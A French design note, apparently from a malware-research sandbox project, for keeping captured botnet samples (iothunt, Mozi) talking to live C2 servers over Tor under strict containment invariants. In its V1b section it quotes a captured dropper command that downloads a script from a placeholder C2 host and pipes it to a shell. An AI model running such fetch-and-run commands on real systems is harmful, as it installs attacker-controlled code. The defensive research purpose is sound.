<!--
  SPDX-License-Identifier: LicenseRef-CMSD-1.0
  Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
  Source-Disclosed License — All rights reserved except as expressly granted.
  See LICENCE-CMSD-1.0.md for terms.
-->

# SBX Vivarium : C2 vivant, permanence, DHT privée (#4663)

Suite de #4661 (C2 Catcher adaptateurs). Trois volets. **Tous OFF par défaut**, armés par geste explicite, un passage
à la fois, audités. Base déjà en place : relais Tor du puits (`internal/puits/relais_tor.go` : `prendreRelaisTor`,
`composerTor`, une connexion par passage, SOCKS 127.0.0.1 seulement), réglage `[c2.relais_tor]`, file de notifications
`secubox-garde`.

## Invariants (non négociables, vérifiés en relecture)

1. Aucune sortie vers une cible réelle sauf le canal de contrôle vers le C2 **armé**, et **seulement par Tor**. Jamais
   notre IP. Tor absent → refus, jamais en clair (déjà garanti par relais_tor.go).
2. Les attaques du robot (exploits, scans, C2 secondaires, DHT publique) restent **coupées au puits**. Diode.
3. Rien de ce que le C2 envoie n'est **exécuté** ni **relayé vers un tiers**. Les modules sont rangés pour analyse.
4. Liste blanche de C2 **par session** ; un nouveau C2/pair annoncé par le robot n'est jamais relayé sans ré-armement.
5. Échec fermé ; OFF par défaut (réglage absent = inerte, mode #4661).

## V-vivant — canal de contrôle + modules

- Geste `c2-vivant-armer ID DEST[,DEST…]` (ctl root, sudoers étroit) : arme pour CE passage la liste de C2 autorisés
  au relais Tor. `c2-vivant-desarmer ID`. Réutilise `prendreRelaisTor` étendu d'« une connexion » à « les connexions
  vers un DEST de la liste » (toujours bornées : nombre, octets/sens, durée).
- Modules poussés par le C2 (réponse de téléchargement sur le canal) : captés, rangés `c2/modules/<sha>`, bornés,
  **jamais** déposés dans le clone ni exécutés. Journal `verdict:"emule"`/`"relais_tor"` selon le cas.
- Un DEST hors liste reste au puits (`hors_session`/inerte). Changement de C2 observé → proposition de ré-armement.

## Signalement (dormant → activation)

- Tant que le C2 n'envoie rien : silence.
- À une activation — tâche reçue (iothunt `#TASK`, Mozi ordre), push de module, nouveau C2/pair annoncé — le puits écrit
  une alerte `alertes.jsonl` du passage ET enfile une notification `secubox-garde` (courriel/SMS) + une entrée Hall +
  `audit.log`. Débit borné (une alerte par type et par fenêtre, pas d'inondation). Le contenu de l'ordre est enregistré,
  jamais exécuté.

## Permanence (vivarium : proposer → armer)

- Détection : le puits voit un **C2 vivant** (échange établi, pas un SYN mort) dans une session → émet une PROPOSITION
  (`propositions.jsonl` + Hall), jamais automatique.
- `permanence-armer ID` (geste) → pensionnaire : le clone est maintenu vivant au-delà de `DUREE_MAX` (240 s), borné
  CPU/mémoire/disque (cgroup du LXC), **un seul pensionnaire à la fois** (quota à élargir plus tard). `permanence-retirer ID`.
- Arrêt automatique si une borne est franchie ; audité. Disque : passages déjà sur SSD (gk6).

## V4 — DHT privée (Mozi)

- Étend le décodeur `c2_dht.go` (observation, #4661) d'une **réponse** bornée aux `find_node`/`get_peers` : ne désigne
  QUE des adresses du pont (`10.101.0.0/24` : autres clones, puits), jamais un pair public. `announce_peer` enregistré,
  jamais propagé. Réponses seulement si V4 armé pour le passage ; sinon observation seule.

## Hors périmètre / plus tard

V6 signatures défensives ; quota > 1 pensionnaire ; port UDP d'origine ; vue Hall dédiée vivarium (au-delà du panneau
existant). iothunt HTTP en vrai : attend une vraie capture de dropper iothunt (pas de session fabriquée).

## V1b — servir iothunt inertement (pour qu'il VIVE)

Constat (11/12, rejeu des sessions iothunt `20261210T091150Z…`, `20261208T232836Z…`) : la commande déposée est
`wget http://<C2>:8081/agent/install?token=… ; sh`. Le port 8081 tombe sur l'acceptant TCP (ne sert rien) et #4657
refuse la requête (`?token=`). L'agent ne s'installe donc jamais dans le clone → V1 (checkin/poll → OK 60) jamais exercé.

Pour garder iothunt vivant dans le vivarium, le C2 Catcher doit SERVIR lui-même, inertement, les artefacts iothunt
au clone :
- Reconnaître `/agent/install` et `/agent/agent.sh` (quel que soit le port, via l'acceptant + un aiguillage HTTP) et
  répondre avec le script CAPTURÉ correspondant, pris dans le CATALOGUE du banc (jamais un nouveau binaire) — armé par
  geste, jamais par défaut (c'est servir du code au clone). Le `token`/`agent_id` restent ceux du script capturé.
- L'agent s'installe alors et commence ses `checkin`/`poll` → V1 répond `OK 60`/vide → on observe le robot vivant.
- Rien n'est exécuté côté hôte ; tout reste dans le clone confiné, sortie coupée au puits (sauf C2 armé par Tor).
Invariant : ne JAMAIS servir un install/agent non issu d'une capture déjà au catalogue ; geste explicite ; OFF par défaut.
